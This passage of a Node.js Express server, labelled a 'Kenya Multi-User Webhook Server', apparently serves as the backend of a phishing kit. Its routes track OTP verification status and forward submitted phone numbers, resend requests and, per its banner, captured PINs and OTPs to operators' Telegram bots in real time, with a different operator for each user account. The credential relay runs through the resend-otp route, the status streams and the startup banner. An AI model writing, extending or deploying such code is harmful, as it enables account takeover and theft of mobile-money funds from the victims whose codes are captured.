    if (verification.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });
    
    return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  });

  app.get(`${R}/stream-otp-status`, (req, res) => {
    const { phone } = req.query;
    if (!phone) return res.status(400).json({ success: false, message: 'Phone required' });
    const verification = user.otpVerifications.get(phone);
    if (verification && verification.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: verification.status })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`otp:${phone}`, res);
  });

  app.post(`${R}/resend-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, timestamp } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' });
    const pe = validatePhoneNumber(phoneNumber);
    if (!pe.valid) return res.status(400).json({ success: false, message: pe.error });
    
    const text = `🔄 <b>${sanitize(user.name)} - OTP RESEND</b>\n\n📱 <code>${phoneNumber}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`;
    const r = await sendMsg(user, text);
    r.ok
      ? res.json({ success: true, message: 'Resend notification sent' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.err });
  });
});

// ─── 404 + ERROR ──────────────────────────────────────────────────────────
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found', path: req.path }));
app.use((err, req, res, _next) => {
  logger.error('Unhandled Express error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ─── GRACEFUL SHUTDOWN ────────────────────────────────────────────────────
const shutdown = async (sig) => {
  logger.info(`${sig} — shutting down`);
  server.close();
  for (const u of users.values()) { u.dupes.clear(); u.tgQueue?.flush('shutting down'); }
  process.exit(0);
};
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT',  () => shutdown('SIGINT'));
process.on('uncaughtException',  (e) => logger.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ─── START ────────────────────────────────────────────────────────────────
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🇰🇪 Kenya Multi-User Webhook Server`);
  console.log(`🚀 Port: ${PORT}`);
  console.log(`🌐 Webhook base: ${CFG.WEBHOOK_URL || '⚠️  WEBHOOK_URL not set!'}`);
  console.log(`💰 Currency: KES (Kenyan Shilling)`);
  console.log(`📞 Country code: +254`);
  console.log(`👥 Users: ${users.size}/${CFG.MAX_USERS}`);
  console.log(`🔄 Mode: NO CACHING - All logins require OTP`);
  console.log(`🔐 PIN/OTP PERSISTENCE - Shown at top, middle, and bottom of messages`);
  users.forEach((u, l) => console.log(`   ⏳ ${u.name}: /api/${l}/*`));
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});